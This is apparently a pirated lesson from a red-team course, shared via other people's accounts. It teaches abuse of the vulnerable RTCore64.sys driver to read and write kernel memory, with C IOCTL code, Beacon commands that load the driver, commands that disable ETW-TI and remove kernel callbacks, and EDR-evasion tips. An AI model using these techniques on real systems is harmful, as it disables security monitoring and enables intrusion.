# Disclaimer

> [!INFO] Info
> This course is written by Zero-Point Security, and they provide excellent materials. If you enjoy their course, please support them and take courses and certification with them, as their certifications are among the most valuable on the market. You will also benefit from more recent versions.

I decided to share this course for free, because there are a lot of people who would resell it, with no added value. Please, do not ask for PDF, PDF file format is not the main format offered by them. Finally, there is no need to always chase the "latest" version of the course, few months or years old is OK and should not be an excuse to not start learning; fundamentals of each topic (AD pentest, web pentest, SoC, Threat Hunting...) don't and won't change. If you want latest and most up to date content, you must find blogs, follow the news, read specialized websites.

Just a heads up on updates: If you're wondering if I have the latest updated version of this course, "bro do you have updated course?!!!", the answer is no. Sourcing these means dealing with other people's accounts, so grabbing constant updates just isn't feasible. Plus, you aren't missing much. Honestly, 95% of the core material in these courses stays exactly the same anyway.

Don't fall into the trap of wasting time looking for the "absolute last latest" files when you could just start studying now. Master the fundamentals with this, and once you're autonomous, you can catch up on the newest stuff through specialized blogs and research articles.

Enjoy, and never stop learning,

Tamarisk / @OffsecExam https://linktr.ee/offsecexam

# Vulnerable Drivers

The two lessons on kernel callbacks and ETW-Ti explained how these telemetries are generated in the kernel, and how manipulating kernel memory can be used to disable them.  In case it's not obvious, this cannot be achieved directly from user mode - we require access to kernel memory.  The most realistic means of doing this is via a kernel mode driver.

Unfortunately, you can't just write your own driver because of a protection called 'driver signature enforcement'.  This is a security feature that prevents a driver from loading unless it has been digitally signed by Microsoft through their Hardware Developer Program.

The only feasible option that we have is to leverage a legitimate driver that either has an exploitable vulnerability that allows code execution within the kernel; or just a "badly designed" one that exposes one or more [IOCTLs](https://learn.microsoft.com/en-us/windows-hardware/drivers/kernel/introduction-to-i-o-control-codes) that can be used to read and/or write arbitrary kernel memory.

[LOLDrivers](https://www.loldrivers.io/) is an excellent resource for looking up such drivers.

You can use resources such as this to enumerate a target to see if it already happens to have a vulnerable driver installed, or you can download a copy of a vulnerable driver and install it yourself.  The only requirement to install a driver is local admin access.

## RTCore64

For example, [RTCore64.sys](https://www.loldrivers.io/drivers/e32bc3da-4db1-4858-a62c-6fbe4db6afbd/) is a driver used in MSI's Afterburner software (used for overclocking GPUs), which exposes two such IOCTLs to user mode.  The first allows you to read from any kernel memory address and the second allows you to write to any kernel memory address.  These two primitives alone can be used to develop offensive capabilities for enumerating and disabling various protections that are implemented in the kernel.

The driver expects data in the requests to be in the following format:

```c
struct RTCORE64_MEMORY {
	BYTE    Pad0 [ 8 ];
	DWORD64 Address;
	BYTE    Pad1 [ 8 ];
	DWORD   WriteSize;
	DWORD   Value;
	BYTE    Pad3 [ 16 ];
};
```

To read memory, simply give it the target memory address and the amount of data to read:

```c
RTCORE64_MEMORY memoryRead;
memset ( &memoryRead, 0, sizeof ( RTCORE64_MEMORY ) );

memoryRead.Address  = address;	// the address to read from
memoryRead.ReadSize = size;		// the length of data to read

DWORD bytesReturned = 0;

DeviceIoControl(
    hDriver,
    RTCORE64_MEMORY_READ_IOCTL,
    &memoryRead,
    sizeof ( memoryRead ),
    &memoryRead,
    sizeof ( memoryRead ),
    &bytesReturned,
    NULL);
```

The data will be returned in the `memoryRead.Value` field.

To write to kernel memory, give it the target memory address, the length of data to write, and the data itself:

```c
RTCORE64_MEMORY memoryWrite;
memset ( &memoryWrite, 0, sizeof ( RTCORE64_MEMORY ) );

memoryWrite.Address   = address;  // the address to write to
memoryWrite.WriteSize = size;     // the length of data
memoryWrite.Value     = value;    // the data itself

DWORD bytesReturned;

DeviceIoControl(
    hDriver,
    RTCORE64_MEMORY_WRITE_IOCTL,
    &memoryWrite,
    sizeof ( memoryWrite ),
    &memoryWrite,
    sizeof ( memoryWrite ),
    &bytesReturned,
    NULL);
```

> [!INFO] Info
> Because of the specific nature of each driver, you will need to talk to a given driver in a way that it expects.  Each will have their own IOCTL codes, expected data formats, quirks, and limitations.

## Driver BOFs

I have implemented a number of kernel abuses as BOFs, and wrapped them in custom Beacon commands under the "Kernel Tradecraft" command group.

```
beacon> help

Kernel Tradecraft
=================
Kernel tradecraft via RTCore64.sys. These commands expect the driver to already be loaded.

    disable_etwti              Disable ETW-TI
    list_callbacks             List Kernel callbacks
    remove_callback            Remove a Kernel callback
```

To use these, ensure you have loaded the RTCore driver first.

```
beacon> cd C:\Windows\System32\drivers
beacon> upload C:\Tools\driver-bofs\drivers\RTCore64.sys

beacon> run sc create RTCore64 type= kernel binPath= C:\Windows\System32\drivers\RTCore64.sys start= demand
[SC] CreateService SUCCESS

beacon> run sc start RTCore64
SERVICE_NAME: RTCore64
        TYPE               : 1  KERNEL_DRIVER
        STATE              : 4  RUNNING
                                (STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN)
        WIN32_EXIT_CODE    : 0  (0x0)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0
        PID                : 0
        FLAGS              :
```

### Suspicious ntoskrnl image loads

A lot of kernel tradecraft involves figuring out the addresses of key structures in kernel memory, such as the callback lists.  One way this can be done is to load _ntoskrnl.exe_ into the current process, search it for a set of instructions to get the relative offset to whatever you're looking for, and then adding that offset to the kernel's base address to get its real address in memory.

My current implementation for removing registry callbacks does exactly this.  It:

- Calls _LoadLibraryExA_ to load _ntoskrnl.exe_.
- Calls _GetProcAddress_ to find the _CmUnRegisterCallback_ function.
- Walks the function looking for a `lea rcx,[nt!CallbackListHead]` instruction.
- Extracts the address that holds the RVA of the callback list.

Some EDRs will alert when the kernel image is loaded into a process, to varying degrees of aggressiveness.  You can get around some by ensuring you're running the BOF in a Microsoft signed executable, others may require you to avoid the image load entirely.  In those cases, using a pre-calculated offset based on the kernel version may be a better solution.
